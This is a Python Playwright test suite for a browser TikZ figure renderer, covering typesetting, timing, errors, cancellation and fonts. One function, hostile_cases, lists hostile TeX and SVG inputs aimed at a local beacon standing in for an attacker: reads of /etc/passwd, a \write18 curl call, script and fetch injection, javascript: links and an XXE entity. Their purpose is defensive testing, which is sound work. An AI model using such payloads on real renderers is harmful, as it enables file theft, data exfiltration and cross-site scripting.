#!/usr/bin/env python3
"""Tests for ```tikz figures (FindAndAsk/PageKit/figures/tikz.js and
vendor/tikzjax), in headless Chrome, in the style of ../run_pagekit_tests.py.

The bundle is served from one origin with the app's path rules, a fixed
content-type table (today's plus "gz") and the contract's target policy as a
header on every response (page and workers). Every request the page or its
workers attempt is recorded; a real HTTP server on 127.0.0.1 stands in for an
attacker's beacon.

Figures go through standin/tikz-standin.js, which plays page.js's part of
the registry (lazy load, budget + cancel, SVG sanitizing, placing, fonts)
until page.js drives figures itself. When page.js does (it calls
SKPageKitFigures), test_real_page also runs ```tikz fences through
SKPageKit.render on the real page.html.

Usage: python3 run_tikz_tests.py [--chrome /usr/bin/google-chrome] [--quick]
--quick skips the slow budget tests (each waits out a 15 s budget).
"""

import argparse
import json
import os
import re
import subprocess
import sys
import tempfile
import time
import traceback
from urllib.parse import urlsplit

from playwright.sync_api import sync_playwright

import tikz_harness as H

TIKZ_DIR = os.path.join(H.PAGEKIT, "vendor", "tikzjax")


class Results:
    def __init__(self):
        self.passed = 0
        self.failed = []

    def check(self, name, condition, detail=""):
        if condition:
            self.passed += 1
            print("  ok    %s" % name)
        else:
            self.failed.append("%s %s" % (name, detail))
            print("  FAIL  %s %s" % (name, str(detail)[:400]))


# ---------------------------------------------------------------------------
# Figures

PLAIN = r"""\begin{tikzpicture}[scale=1.2]
  \draw[->] (-0.2,0) -- (3.2,0) node[right] {$x$};
  \draw[->] (0,-0.2) -- (0,2.2) node[above] {$y$};
  \draw[thick, domain=0:3, smooth] plot (\x, {0.2*\x*\x});
  \fill (1.5,0.45) circle (1.5pt) node[above left] {$P$};
\end{tikzpicture}"""

TIKZCD = r"""\begin{tikzcd}
A \arrow[r, "f"] \arrow[d, "g"'] & B \arrow[d, "h"] \\
C \arrow[r, "k"'] & D
\end{tikzcd}"""

PGFPLOTS = r"""\begin{tikzpicture}
\begin{axis}[xlabel=$x$, ylabel={$f(x)$}, width=7cm, height=5cm, grid=major]
\addplot[domain=-2:2, samples=40, thick, blue] {x^2 - 1};
\addlegendentry{$x^2-1$}
\end{axis}
\end{tikzpicture}"""

MATH_NODES = r"""\usetikzlibrary{arrows.meta,positioning}
\begin{tikzpicture}[>=Stealth, node distance=2.5cm]
\node (a) {$\mathbb{R}^n$};
\node[right=of a] (b) {$\text{im}\,T \subseteq \mathbb{R}^m$};
\draw[->] (a) -- node[above] {$T(\mathbf{x}) = A\mathbf{x}$} (b);
\node[below=0.6cm of a, draw, rounded corners] {\textbf{Kernel:} $\ker T = \{\mathbf{0}\}$};
\end{tikzpicture}"""

FULL_DOCUMENT = r"""\documentclass{standalone}
\usepackage{tikz}
\usepackage{amsmath, amssymb}
\usetikzlibrary{calc}
\begin{document}
\begin{tikzpicture}
\coordinate (A) at (0,0); \coordinate (B) at (3,0); \coordinate (C) at (1,2);
\draw (A) -- (B) -- (C) -- cycle;
\draw[dashed] (C) -- ($(A)!(C)!(B)$) node[below] {$h$};
\end{tikzpicture}
\end{document}"""

BARE_BODY = r"""\draw (0,0) rectangle (2,1);
\node at (1,0.5) {bare};"""

TEX_ERROR = "\\begin{tikzpicture}\n\\draw (0,0) -- (1,1);\n\\undefinedmacro\n\\end{tikzpicture}"

AFTER = r"\begin{tikzpicture}\draw (0,0) circle (1) node {$\pi$};\end{tikzpicture}"


def hostile_cases(B):
    return [
        ("input-paths", "\\begin{tikzpicture}\\draw (0,0)--(1,1);\\input{/etc/passwd}\\input{../../page.html}\\input{../SKAskPageTypesetter.m}\\end{tikzpicture}"),
        ("input-url", "\\begin{tikzpicture}\\draw (0,0)--(1,1);\\input{%s/beacon?input}\\end{tikzpicture}" % B),
        ("openin", "\\newread\\r\\openin\\r=%s/beacon?openin \\openin\\r=/etc/hosts \\openin\\r=page.js \\openin\\r=sk-tikz/core.dump.gz "
                   "\\begin{tikzpicture}\\draw (0,0)--(1,1);\\end{tikzpicture}" % B),
        ("write18", "\\immediate\\write18{curl %s/beacon?w18}\\begin{tikzpicture}\\draw (0,0)--(1,1);\\end{tikzpicture}" % B),
        ("openout", "\\newwrite\\w\\immediate\\openout\\w=%s/beacon?out \\immediate\\write\\w{x}\\immediate\\closeout\\w "
                    "\\begin{tikzpicture}\\draw (0,0)--(1,1);\\end{tikzpicture}" % B),
        ("raw-svg-special", "\\begin{tikzpicture}\\draw (0,0)--(1,1);\\special{dvisvgm:raw "
                            "<image href=\"%s/beacon?img\" width=\"10\" height=\"10\"/><script>fetch('%s/beacon?s')</script>"
                            "<a href=\"javascript:alert(1)\"><text>x</text></a><foreignObject><iframe src=\"%s/beacon?if\"></iframe></foreignObject>"
                            "<rect style=\"fill:url(%s/beacon?css)\" onload=\"alert(1)\" width=\"5\" height=\"5\"/>"
                            "<style>@import url(%s/beacon?imp);</style><use href=\"%s/beacon?use#x\"/>"
                            "<animate attributeName=\"href\" to=\"javascript:alert(1)\"/><set attributeName=\"onclick\" to=\"alert(1)\"/>"
                            "<g fill=\"url(%s/beacon?fill)\" filter=\"url(%s/beacon?f#x)\" clip-path=\"url(%s/x#y)\"/>}\\end{tikzpicture}"
                            % (B, B, B, B, B, B, B, B, B)),
        ("raw-doctype", "\\begin{tikzpicture}\\draw (0,0)--(1,1);\\special{dvisvgm:raw <!DOCTYPE x [<!ENTITY e SYSTEM \"%s/beacon?xxe\">]>&e;}\\end{tikzpicture}" % B),
        ("raw-break-out", "\\begin{tikzpicture}\\draw (0,0)--(1,1);\\special{dvisvgm:raw </g></g></g></svg><img src=\"%s/beacon?out\"><svg onload=\"alert(1)\">}\\end{tikzpicture}" % B),
        ("html-special", "\\begin{tikzpicture}\\draw (0,0)--(1,1);\\special{html:<a href=\"%s/beacon?h\">}\\special{html:</a>}\\end{tikzpicture}" % B),
        ("ps-special", "\\begin{tikzpicture}\\draw (0,0)--(1,1);\\special{ps: (%s/beacon?ps) run}\\special{header=%s/beacon?hdr}\\end{tikzpicture}" % (B, B)),
        ("color-special", "\\begin{tikzpicture}\\special{color push rgb 1 0 0\"><script>alert(1)</script>}\\draw (0,0)--(1,1);\\special{color pop}\\end{tikzpicture}"),
        ("href", "\\begin{tikzpicture}\\node {\\href{%s/beacon?href}{x}};\\end{tikzpicture}" % B),
        ("usepackage", "\\usepackage{hyperref}\\begin{tikzpicture}\\draw (0,0)--(1,1);\\end{tikzpicture}"),
        ("library-path", "\\usetikzlibrary{../../page}\\begin{tikzpicture}\\draw (0,0)--(1,1);\\end{tikzpicture}"),
        ("font-file", "\\font\\x=%s/beacon?font \\begin{tikzpicture}\\node {\\x a};\\end{tikzpicture}" % B),
    ]


AUDIT_SVG_JS = r"""
(svgText) => {
  const problems = [];
  const doc = new DOMParser().parseFromString(svgText.replace(/([\s"'\/])on([a-z]+\s*=)/gi, '$1x-on$2'), 'image/svg+xml');
  if (doc.getElementsByTagName('parsererror').length) return ['does not parse'];
  const allowed = ['svg','g','path','text','tspan','defs','clipPath','mask','linearGradient','radialGradient','stop',
                   'pattern','use','rect','circle','ellipse','line','polyline','polygon','marker','symbol'];
  for (const el of doc.querySelectorAll('*')) {
    if (!allowed.includes(el.localName)) problems.push('element <' + el.localName + '>');
    for (const a of Array.from(el.attributes)) {
      const n = a.name.toLowerCase(), v = a.value;
      if (n.startsWith('on') || n.startsWith('x-on')) problems.push('handler ' + n);
      if (n === 'style' || n === 'class') problems.push(n + ' attribute');
      if (/javascript:|data:|beacon|127\.0\.0\.1/i.test(v)) problems.push('bad value in ' + n + ': ' + v.slice(0, 60));
      if (/url\s*\(/i.test(v.replace(/url\(#[\w.-]+\)/g, ''))) problems.push('non-local url() in ' + n);
      if ((n === 'href' || n === 'xlink:href') && !/^#[\w.-]+$/.test(v)) problems.push('href ' + v.slice(0, 60));
    }
  }
  return problems;
}
"""


def raw_render(run, source):
    """The module's own output, before any sanitizer: {svg} or {error}."""
    return run.page.evaluate("""async (s) => {
        const t0 = performance.now();
        try { const out = await SKPageKitFigures.get('tikz').render(s, {columnWidth: 492, fontSize: 11.5, palette: {}});
              return {svg: out.svg, ms: performance.now() - t0}; }
        catch (e) { return {error: String(e && e.message || e), isError: e instanceof Error, ms: performance.now() - t0}; } }""", source)


def ensure_module(run):
    """Loads figures/tikz.js through the stand-in (a trivial figure)."""
    return run.figure(r"\tikz\draw (0,0) -- (1,0);")


def tikz_requests(run):
    return [p for p, _ in run.internal if p.startswith("/vendor/tikzjax/") or p == "/figures/tikz.js"]


def live_workers(run, settle_ms=0):
    """Workers not yet closed; waits up to settle_ms for them to close (Chrome
    reports the close of a worker stopped inside WebAssembly a moment later)."""
    waited = 0
    while True:
        live = [w for w in run.workers if not getattr(w, "_sk_closed", False)]
        if not live or waited >= settle_ms:
            return live
        run.page.wait_for_timeout(250)
        waited += 250


def track_workers(run):
    def on_worker(w):
        def closed(*args):
            w._sk_closed = True
        w._sk_closed = False
        w.on("close", closed)
    run.page.on("worker", on_worker)


def clean_run(results, run, label, beacon=None, allow_errors=()):
    run.page.wait_for_timeout(300)
    results.check("%s: no request left the bundle's origin" % label, not run.external_requests(), repr(run.external_requests()[:4]))
    results.check("%s: every bundle request was for a file that exists" % label, all(s == 200 for _, s in run.internal),
                  repr([p for p, s in run.internal if s != 200][:6]))
    results.check("%s: no CSP violations" % label, not run.csp_violations(), repr(run.csp_violations()[:2]))
    errors = [m for m in run.console if m.startswith("pageerror") and not any(a in m for a in allow_errors)]
    results.check("%s: no page or worker errors" % label, not errors, repr(errors[:3]))
    if beacon is not None:
        results.check("%s: beacon never hit" % label, not beacon.hits, repr(beacon.hits[:4]))


# ---------------------------------------------------------------------------

def test_bundle(results):
    print("bundle")
    total, served, unserved = 0, [], []
    for root, dirs, files in os.walk(TIKZ_DIR):
        for f in files:
            full = os.path.join(root, f)
            total += os.path.getsize(full)
            rel = "/" + os.path.relpath(full, H.PAGEKIT).replace(os.sep, "/")
            (served if H.bundle_file_for(rel, overlay=False)[0] else unserved).append(rel)
    results.check("tikz bundle: only licence files and VERSIONS are not servable", all(re.search(r"/(LICENSE[^/]*|VERSIONS)$", u) for u in unserved), repr(unserved))
    results.check("tikz bundle: GPL licence text present", os.path.isfile(os.path.join(TIKZ_DIR, "LICENSE")) and
                  "GNU GENERAL PUBLIC LICENSE" in open(os.path.join(TIKZ_DIR, "LICENSE"), encoding="utf-8").read())
    results.check("tikz bundle: no page-side loader, no source maps, no TrueType copies",
                  not [s for s in served + unserved if re.search(r"tikzjax\.js$|\.map$|\.ttf$|/bakoma/", s)])
    css = open(os.path.join(TIKZ_DIR, "fonts.css"), encoding="utf-8").read() + open(os.path.join(TIKZ_DIR, "sk-extra-fonts.css"), encoding="utf-8").read()
    urls = re.findall(r"url\(([^)]+)\)", css)
    missing = [u for u in urls if not os.path.isfile(os.path.join(TIKZ_DIR, u.strip("'\"")))]
    results.check("tikz bundle: every face the two CSS files name is present (%d)" % len(urls), urls and not missing, repr(missing[:5]))
    faces = set(os.listdir(os.path.join(TIKZ_DIR, "fonts")))
    named = set(u.strip("'\"").split("/")[-1] for u in urls)
    results.check("tikz bundle: no font file the CSS does not name", faces == named, repr(sorted(faces - named)[:5]))
    worker = open(os.path.join(TIKZ_DIR, "sk-tikz-worker.js"), encoding="utf-8").read()
    listed = json.loads(re.search(r"var TEX_FILES = (\[.*?\]);", worker).group(1))
    present = sorted(f[:-3] for f in os.listdir(os.path.join(TIKZ_DIR, "tex_files")))
    results.check("tikz bundle: the worker's TEX_FILES list matches tex_files/", sorted(listed) == present,
                  repr(sorted(set(listed) ^ set(present))[:5]))
    module = open(os.path.join(H.PAGEKIT, "figures", "tikz.js"), encoding="utf-8").read()
    results.check("tikz module: no eval, Function, innerHTML or string timers",
                  not re.search(r"\beval\(|new Function|\binnerHTML\b|insertAdjacentHTML|setTimer\(['\"]", module))
    print("        tikz bundle: %d files, %d bytes (%.1f MB)" % (len(served) + len(unserved), total, total / 1048576.0))


def test_figures(browser, results):
    print("figures")
    run = H.PageRun(browser)
    run.load()
    before = list(run.internal)
    results.check("figures: nothing of TikZ requested before the first fence", not [p for p, _ in before if "tikz" in p.replace("tikz-standin", "")],
                  repr(before))
    timings = []
    cases = [("plain", PLAIN), ("tikz-cd", TIKZCD), ("pgfplots", PGFPLOTS), ("math-in-nodes", MATH_NODES),
             ("full-document", FULL_DOCUMENT), ("bare-body", BARE_BODY)]
    for name, source in cases:
        t0 = time.time()
        raw = raw_render(run, source) if name != "plain" else None
        if name == "plain":
            out = run.figure(source)
            ok = out["ok"]
            raw = raw_render(run, source)
        ok = "svg" in raw
        timings.append((name, raw.get("ms")))
        results.check("figures/%s: typeset" % name, ok, raw.get("error", ""))
        if not ok:
            continue
        svg = raw["svg"]
        problems = run.page.evaluate(AUDIT_SVG_JS, svg)
        results.check("figures/%s: module output is clean SVG" % name, not problems, "; ".join(problems[:5]))
        info = run.page.evaluate("""(svg) => {
            const d = new DOMParser().parseFromString(svg, 'image/svg+xml'); const s = d.documentElement;
            const fams = [...new Set(Array.from(d.querySelectorAll('text[font-family]')).map(t => t.getAttribute('font-family')))];
            const notLoaded = fams.filter(f => !document.fonts.check('10px "' + f + '"'));
            return {w: parseFloat(s.getAttribute('width')), h: parseFloat(s.getAttribute('height')), vb: s.getAttribute('viewBox'),
                    texts: d.querySelectorAll('text').length, paths: d.querySelectorAll('path').length, fams, notLoaded};
        }""", svg)
        results.check("figures/%s: has paths and a viewBox" % name, info["paths"] > 0 and info["vb"], repr(info))
        if name != "bare-body":
            results.check("figures/%s: has text in Computer Modern faces" % name, info["texts"] > 0 and info["fams"] and
                          all(re.match(r"^(cm|msa|msb|eu)", f) for f in info["fams"]), repr(info["fams"]))
        results.check("figures/%s: every face its text uses was loaded when render resolved" % name, not info["notLoaded"], repr(info))
        out = run.figure(source)
        results.check("figures/%s: placed through the sanitizer and within the column" % name,
                      out["ok"] and 0 < out["width"] <= 492.5, repr(out))
    clean_run(results, run, "figures")
    worker_files = [p for p in tikz_requests(run) if p.endswith(".gz")]
    results.check("figures: each bundle file fetched once per page", len(worker_files) == len(set(worker_files)), repr(worker_files))
    results.check("figures: one worker for the whole page", len(run.workers) == 1, "%d workers" % len(run.workers))
    run.page.screenshot(path=os.path.join(H.OUT, "tikz-figures.png"), full_page=True)
    for name, ms in timings:
        print("        %s: %.0f ms" % (name, ms or -1))
    # PDF: text must come out as Computer Modern glyphs embedded in the PDF.
    pdf = os.path.join(H.OUT, "tikz-figures.pdf")
    run.page.pdf(path=pdf, width="612px", height="2000px", print_background=True)
    try:
        fonts = subprocess.run(["pdffonts", pdf], capture_output=True, text=True, timeout=30).stdout
        embedded = [l.split()[0] for l in fonts.splitlines()[2:] if re.search(r"\byes\b", l)]
        results.check("figures: Computer Modern faces embedded in the PDF", any(re.search(r"cm(r|mi|sy)10", f, re.I) for f in embedded), fonts[:600])
    except FileNotFoundError:
        print("        (pdffonts not available; PDF font check skipped)")
    run.close()


def test_timing(browser, results):
    print("timing")
    rows = []
    for name, source in (("plain", PLAIN), ("pgfplots", PGFPLOTS), ("tikz-cd", TIKZCD)):
        run = H.PageRun(browser)
        run.load()
        t0 = time.time()
        first = run.figure(source)
        cold = (time.time() - t0) * 1000
        warm = []
        for _ in range(2):
            t0 = time.time()
            run.figure(source)
            warm.append((time.time() - t0) * 1000)
        rows.append((name, cold, min(warm)))
        results.check("timing/%s: first figure on a page within 8 s (budget 15 s)" % name, first["ok"] and cold < 8000, "%.0f ms" % cold)
        run.close()
    for name, cold, warm in rows:
        print("        %s: first on a page %.0f ms, again on the same page %.0f ms" % (name, cold, warm))


def test_errors(browser, results):
    print("errors")
    run = H.PageRun(browser)
    run.load()
    track_workers(run)
    ensure_module(run)
    out = raw_render(run, TEX_ERROR)
    results.check("errors: a TeX error rejects with an Error", out.get("isError") is True, repr(out))
    msg = out.get("error", "")
    results.check("errors: the message is short and says what and where", msg.startswith("TikZ: ") and len(msg) <= 200 and
                  "Undefined control sequence" in msg and "line 3" in msg, repr(msg))
    results.check("errors: rejected quickly", out["ms"] < 5000, "%.0f ms" % out["ms"])
    out = raw_render(run, "\\usepackage{graphicx}\n\\begin{tikzpicture}\\draw (0,0)--(1,1);\\end{tikzpicture}")
    results.check("errors: an unavailable package is refused before TeX runs", "not available" in out.get("error", "") and out["ms"] < 50, repr(out))
    out = raw_render(run, "Just some prose, no picture.")
    results.check("errors: a fence with no picture is refused", "no tikzpicture" in out.get("error", ""), repr(out))
    out = raw_render(run, "\\def\\a{\\a\\a}\\begin{tikzpicture}\\a\\end{tikzpicture}")
    results.check("errors: runaway recursion ends at TeX's capacity, quickly", "capacity exceeded" in out.get("error", "") and out["ms"] < 6000, repr(out))
    out = raw_render(run, "\\begin{tikzpicture}\\input{nonexistent-file}\\end{tikzpicture}")
    results.check("errors: a missing file rejects quickly", out.get("isError") and out["ms"] < 6000, repr(out))
    out = raw_render(run, "x" * 30000)
    results.check("errors: oversized source refused", "longer than" in out.get("error", ""), repr(out)[:200])
    out = raw_render(run, AFTER)
    results.check("errors: the page's next figure still typesets", "svg" in out, repr(out)[:200])
    clean_run(results, run, "errors")
    run.close()


def test_budget(browser, results, which):
    print("budget (%s)" % which)
    sources = {
        "endless-loop": "\\begin{tikzpicture}\\loop\\iftrue\\repeat\\end{tikzpicture}",
        "growth-write": "\\newwrite\\f\\immediate\\openout\\f=x.txt \\def\\s{" + "x" * 100 + "}"
                        "\\loop\\immediate\\write\\f{\\s\\s\\s\\s\\s\\s\\s\\s}\\iftrue\\repeat \\begin{tikzpicture}\\draw (0,0)--(1,1);\\end{tikzpicture}",
        "growth-dvi": "\\def\\s{" + "x" * 100 + "}\\edef\\s{\\s\\s\\s\\s\\s\\s\\s\\s}\\edef\\s{\\s\\s\\s\\s}"
                      "\\loop\\shipout\\hbox{\\special{\\s}}\\iftrue\\repeat\\begin{tikzpicture}\\draw (0,0)--(1,1);\\end{tikzpicture}",
        "huge-picture": "\\begin{tikzpicture}\\foreach \\i in {1,...,40000} { \\draw (\\i*0.001,0) -- (\\i*0.001,1); }\\end{tikzpicture}",
    }
    source = sources[which]
    run = H.PageRun(browser)
    run.load()
    track_workers(run)
    ensure_module(run)
    results.check("%s: one worker running before" % which, len(live_workers(run)) == 1, "%d" % len(live_workers(run)))
    out = run.figure(source)
    results.check("%s: stopped (budget/cancel or the output cap)" % which, not out["ok"] and out["ms"] <= 15600, repr(out))
    results.check("%s: the worker was terminated" % which, len(live_workers(run, 5000)) == 0, "%d live" % len(live_workers(run)))
    after = run.figure(AFTER)
    results.check("%s: a later figure on the same page works (fresh worker)" % which, after["ok"] and len(run.workers) == 2, repr(after))
    if which == "growth-dvi":
        results.check("%s: stopped by the output cap, before the budget" % which, "too much output" in out["note"] and out["ms"] < 15000, repr(out))
    # The worker shell stops TeX at the output cap by throwing inside it; the
    # throw shows as a worker exception, and the figure is rejected.
    clean_run(results, run, which, allow_errors=("TeX wrote too much",))
    run.close()
    run = H.PageRun(browser)
    run.load()
    after = run.figure(AFTER)
    results.check("%s: a figure on a fresh page works" % which, after["ok"], repr(after))
    run.close()


def test_cancel(browser, results):
    print("cancel")
    run = H.PageRun(browser)
    run.load()
    track_workers(run)
    ensure_module(run)
    out = run.page.evaluate("""async () => {
        const tikz = SKPageKitFigures.get('tikz');
        const a = tikz.render('\\\\begin{tikzpicture}\\\\loop\\\\iftrue\\\\repeat\\\\end{tikzpicture}', {});
        const b = tikz.render('\\\\begin{tikzpicture}\\\\draw (0,0)--(1,1);\\\\end{tikzpicture}', {});
        await new Promise(r => setTimeout(r, 1500));
        const t0 = performance.now();
        tikz.cancel();
        const settle = p => p.then(() => 'resolved', e => 'rejected: ' + e.message);
        const results = await Promise.all([settle(a), settle(b)]);
        return {results, ms: performance.now() - t0};
    }""")
    results.check("cancel: the running and the queued figure are rejected at once", all(r.startswith("rejected: TikZ: cancelled") for r in out["results"]) and out["ms"] < 100, repr(out))
    results.check("cancel: the worker is gone", len(live_workers(run, 5000)) == 0, "%d live" % len(live_workers(run)))
    out = raw_render(run, AFTER)
    results.check("cancel: the next render works on a fresh worker", "svg" in out and len(run.workers) == 2, repr(out)[:200])
    clean_run(results, run, "cancel")
    run.close()


def test_hostile(browser, results, beacon):
    print("hostile")
    for name, source in hostile_cases(beacon.url):
        beacon.hits.clear()
        run = H.PageRun(browser)
        run.load()
        track_workers(run)
        ensure_module(run)
        out = raw_render(run, source)
        if "svg" in out:
            problems = run.page.evaluate(AUDIT_SVG_JS, out["svg"])
            results.check("hostile/%s: module output is clean SVG" % name, not problems, "; ".join(problems[:5]))
            placed = run.figure(source)
            results.check("hostile/%s: placed" % name, placed["ok"], repr(placed))
        else:
            results.check("hostile/%s: rejected with a short message" % name, out.get("isError") and len(out["error"]) <= 200, repr(out))
        results.check("hostile/%s: settled well inside the budget" % name, out["ms"] < 8000, "%.0f ms" % out["ms"])
        page_text = run.page.evaluate("() => document.getElementById('skp-content').innerHTML")
        results.check("hostile/%s: nothing executable reached the page" % name,
                      not re.search(r"<(script|image|img|iframe|foreignObject|a |style)|\son\w+=|beacon\?", page_text), page_text[:300])
        # dvi2html throws for a font it has no metrics for; the figure is rejected.
        clean_run(results, run, "hostile/%s" % name, beacon, allow_errors=("Could not find font",) if name == "font-file" else ())
        run.close()


def test_no_fence(browser, results):
    print("no fence")
    run = H.PageRun(browser)
    run.load()
    run.page.wait_for_timeout(500)
    results.check("no-fence (stand-in): no TikZ file requested, no worker", not tikz_requests(run) and not run.workers, repr(tikz_requests(run)))
    run.close()
    if not page_js_drives_figures():
        print("        (page.js does not drive the registry yet: real-page check skipped)")
        return
    run = H.PageRun(browser, entry=H.ORIGIN + "/page.html", csp=objc_csp())
    run.load()
    run.page.evaluate("() => window.SKPageKit.render('Plain', 'Text and $x^2$, a ```svg-free page.\\n\\n```python\\nprint(1)\\n```')")
    run.page.wait_for_timeout(500)
    results.check("no-fence (page.html): no TikZ file requested, no worker", not tikz_requests(run) and not run.workers, repr(tikz_requests(run)))
    run.close()


EXTRA_FIGURES = [
    ("groupplot-2x2", "\\usepgfplotslibrary{groupplots}\n\\begin{tikzpicture}\n\\begin{groupplot}[group style={group size=2 by 2, horizontal sep=1.5cm, vertical sep=1.5cm}, width=4.5cm, height=3.5cm]\n"
                      "\\nextgroupplot \\addplot {x};\n\\nextgroupplot \\addplot {x^2};\n\\nextgroupplot \\addplot {sin(deg(x))};\n\\nextgroupplot \\addplot {exp(x)};\n\\end{groupplot}\n\\end{tikzpicture}"),
    ("fill-between", "\\usepgfplotslibrary{fillbetween}\n\\begin{tikzpicture}\\begin{axis}[domain=0:2]\\addplot[name path=f, blue] {x};\\addplot[name path=g, red] {x^2};"
                     "\\addplot[blue!20] fill between[of=f and g];\\end{axis}\\end{tikzpicture}"),
    ("polar", "\\usepgfplotslibrary{polar}\n\\begin{tikzpicture}\\begin{polaraxis}\\addplot[domain=0:360, samples=100] {1+cos(x)};\\end{polaraxis}\\end{tikzpicture}"),
    ("box-plot", "\\usepgfplotslibrary{statistics}\n\\begin{tikzpicture}\\begin{axis}[boxplot/draw direction=y]"
                 "\\addplot+[boxplot prepared={median=3, upper quartile=4, lower quartile=2, upper whisker=5.5, lower whisker=1}] coordinates {};"
                 "\\addplot+[boxplot] table[row sep=\\\\, y index=0] {1\\\\ 2\\\\ 2.5\\\\ 3\\\\ 4\\\\ 7\\\\};\\end{axis}\\end{tikzpicture}"),
    ("dateplot", "\\usepgfplotslibrary{dateplot}\n\\begin{tikzpicture}\\begin{axis}[date coordinates in=x, xticklabel=\\month/\\day, xtick=data]"
                 "\\addplot coordinates {(2024-01-01,1) (2024-01-15,3) (2024-02-01,2)};\\end{axis}\\end{tikzpicture}"),
    ("mathtools", "\\usepackage{mathtools}\n\\begin{tikzpicture}\\node {$f \\coloneqq \\begin{dcases} x & x>0 \\\\ -x & \\text{otherwise} \\end{dcases}$};"
                  "\\node at (0,-1.5) {$\\sum_{\\mathclap{1\\le i\\le n}} a_i$};\\end{tikzpicture}"),
    ("pgfplotstable", "\\usepackage{pgfplotstable}\n\\begin{tikzpicture}\\node {\\pgfplotstabletypeset[col sep=comma]{a,b\n1,2\n3,4\n}};\\end{tikzpicture}"),
    ("hatched", "\\usetikzlibrary{patterns}\n\\begin{tikzpicture}\\fill[pattern=north east lines] (0,0) rectangle (2,2);\\draw (0,0) rectangle (2,2);\\end{tikzpicture}"),
    ("crosshatch", "\\usetikzlibrary{patterns}\n\\begin{tikzpicture}\\fill[pattern=crosshatch, pattern color=blue] (0,0) rectangle (2,2);\\end{tikzpicture}"),
    ("drop-shadow", "\\usetikzlibrary{shadows}\n\\begin{tikzpicture}\\node[draw, fill=white, drop shadow, minimum width=3cm, minimum height=2cm] {box};\\end{tikzpicture}"),
    ("faded-edge", "\\usetikzlibrary{fadings}\n\\begin{tikzpicture}\\fill[red, path fading=east] (0,0) rectangle (4,2);\\end{tikzpicture}"),
    ("own-fading", "\\usetikzlibrary{fadings}\n\\tikzfading[name=fade out, inner color=transparent!0, outer color=transparent!100]\n"
                   "\\begin{tikzpicture}\\fill[blue, path fading=fade out] (0,0) circle (1.5);\\end{tikzpicture}"),
]

ELEMENT_PIXELS_JS = r"""
(index) => { const s = document.querySelectorAll('#skp-content .skp-figure > svg')[index]; const b = s.getBoundingClientRect();
             return [b.left, b.top, b.width, b.height]; }
"""


def figure_pixels(run, index):
    """The placed figure as an RGB image (PIL), or None without PIL."""
    try:
        from PIL import Image
        import io
    except ImportError:
        return None
    x, y, w, h = run.page.evaluate(ELEMENT_PIXELS_JS, index)
    png = run.page.screenshot(clip={"x": x, "y": y, "width": max(1, w), "height": max(1, h)})
    return Image.open(io.BytesIO(png)).convert("RGB")


def ink(image, box=None):
    """Mean darkness 0..1 of an area."""
    area = image.crop(box) if box else image
    pixels = list(area.getdata())
    return sum(765 - (r + g + b) for r, g, b in pixels) / (765.0 * max(1, len(pixels)))


def test_extras(browser, results):
    print("extras (pgfplots libraries, patterns, fadings, shadows)")
    run = H.PageRun(browser, scale=2)
    run.load()
    ensure_module(run)
    placed = 1
    images = {}
    for name, source in EXTRA_FIGURES:
        raw = raw_render(run, source)
        results.check("extras/%s: typeset" % name, "svg" in raw, raw.get("error", ""))
        if "svg" not in raw:
            continue
        results.check("extras/%s: within the budget with room (%.0f ms)" % (name, raw["ms"]), raw["ms"] < 8000)
        problems = run.page.evaluate(AUDIT_SVG_JS, raw["svg"])
        results.check("extras/%s: module output is clean SVG" % name, not problems, "; ".join(problems[:5]))
        results.check("extras/%s: no <use> or <symbol> left for a sanitizer to drop" % name, not re.search(r"<(use|symbol)\b", raw["svg"]))
        out = run.figure(source)
        results.check("extras/%s: placed" % name, out["ok"], repr(out))
        images[name] = figure_pixels(run, placed)
        placed += 1
    if images.get("hatched") is not None:
        img = images["hatched"]
        w, h = img.size
        inside = ink(img, (w * 0.2, h * 0.2, w * 0.8, h * 0.8))
        results.check("extras/hatched: the region is drawn with hatching (partly inked, not solid, not empty)", 0.05 < inside < 0.7, "%.2f" % inside)
    if images.get("crosshatch") is not None:
        img = images["crosshatch"]
        w, h = img.size
        px = list(img.crop((w * 0.2, h * 0.2, w * 0.8, h * 0.8)).getdata())
        blue = sum(1 for r, g, b in px if b > r + 40 and b > g + 40) / float(len(px))
        results.check("extras/crosshatch: blue hatching", 0.05 < blue < 0.9, "%.2f blue" % blue)
    if images.get("faded-edge") is not None:
        img = images["faded-edge"]
        w, h = img.size
        left, right = ink(img, (w * 0.05, h * 0.3, w * 0.2, h * 0.7)), ink(img, (w * 0.8, h * 0.3, w * 0.95, h * 0.7))
        results.check("extras/faded-edge: opaque on the left, faded on the right", left > 0.3 and right < left * 0.5, "left %.2f right %.2f" % (left, right))
    if images.get("own-fading") is not None:
        img = images["own-fading"]
        w, h = img.size
        centre, edge = ink(img, (w * 0.45, h * 0.45, w * 0.55, h * 0.55)), ink(img, (w * 0.05, h * 0.45, w * 0.12, h * 0.55))
        results.check("extras/own-fading: a \\tikzfading fades towards the edge", centre > edge * 2 and centre > 0.2, "centre %.2f edge %.2f" % (centre, edge))
    if images.get("drop-shadow") is not None:
        img = images["drop-shadow"]
        w, h = img.size
        shadow = ink(img, (w * 0.97, h * 0.3, w, h * 0.9))
        results.check("extras/drop-shadow: a grey shadow below right of the box", shadow > 0.1, "%.2f" % shadow)
    clean_run(results, run, "extras")
    run.page.screenshot(path=os.path.join(H.OUT, "tikz-extras.png"), full_page=True)
    run.close()


FONT_CASES = [
    ("mathfrak", "\\begin{tikzpicture}\\node {$\\mathfrak{g}$};\\end{tikzpicture}", "eufm10"),
    ("mathfrak-bold", "\\usepackage{eufrak}\\begin{tikzpicture}\\node {$\\boldsymbol{\\mathfrak{A}}$};\\end{tikzpicture}", "eufb10"),
    ("mathcal", "\\begin{tikzpicture}\\node {$\\mathcal{L}$};\\end{tikzpicture}", "cmsy10"),
    ("mathbb", "\\begin{tikzpicture}\\node {$\\mathbb{R}$};\\end{tikzpicture}", "msbm10"),
    ("euler-script", "\\usepackage[mathscr]{euscript}\\begin{tikzpicture}\\node {$\\mathscr{L}$};\\end{tikzpicture}", "eusm10"),
    ("latexsym", "\\begin{tikzpicture}\\node {$\\Box\\Diamond\\mho\\leadsto$};\\end{tikzpicture}", "lasy10"),
    ("mathscr", "\\begin{tikzpicture}\\node {$\\mathscr{L}$};\\end{tikzpicture}", "skrsfs10"),
    ("mathscr-script-size", "\\begin{tikzpicture}\\node {$x_{\\mathscr{A}}$};\\end{tikzpicture}", "skrsfs7"),
    ("mathrsfs", "\\usepackage{mathrsfs}\\begin{tikzpicture}\\node {$\\mathscr{H}$};\\end{tikzpicture}", "skrsfs10"),
]


def test_fonts(browser, results):
    print("fonts (Euler, latexsym, refusals)")
    run = H.PageRun(browser, scale=3)
    run.load()
